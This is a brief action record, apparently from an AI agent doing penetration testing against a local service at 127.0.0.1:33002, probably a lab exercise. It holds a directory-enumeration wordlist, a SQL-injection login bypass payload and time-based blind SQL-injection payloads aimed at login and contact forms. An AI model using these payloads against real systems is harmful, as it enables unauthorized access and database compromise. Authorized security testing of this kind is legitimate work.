# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"dir_enum","params":{"concurrent":10,"fuzztag":true,"max-body-size":120,"max-requests":40,"method":"GET","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/{{params(d)}}/","variables":{"d":["uploads","files","backup","backups","images","css","js","includes","inc","admin","logs","tmp","temp","data","db","sql","src","app","config","private","secret","cgi-bin","vendor","assets","static","download","downloads","docs","test","old","panel","adminpanel","web","public","html","www","var","usr","etc"]}},"reason":"目录枚举（301/403 为存在）","tool_name":"do_http_request"},{"identifier":"pwd_sqli_bypass","params":{"body":"username=admin\u0026password=x%27+OR+%271%27%3D%271","content-type":"application/x-www-form-urlencoded","max-body-size":1500,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/login.php"},"reason":"password 字段 SQL 注入绕过","tool_name":"do_http_request"},{"identifier":"pwd_sqli_time","params":{"body":"username=admin\u0026password=x%27+AND+SLEEP(3)--+-","content-type":"application/x-www-form-urlencoded","max-body-size":1500,"method":"POST","redirect-times":0,"timeout":20,"url":"http://127.0.0.1:33002/login.php"},"reason":"password 字段时间盲注","tool_name":"do_http_request"},{"identifier":"contact_msg_time_sqli","params":{"body":"name=a\u0026email=b%40b.com\u0026message=x%27+AND+SLEEP(3)--+-","content-type":"application/x-www-form-urlencoded","max-body-size":1500,"method":"POST","redirect-times":0,"timeout":20,"url":"http://127.0.0.1:33002/contact.php"},"reason":"contact message 时间盲注","tool_name":"do_http_request"}],"identifier":"dir_enum_and_pwd_sqli"}
```

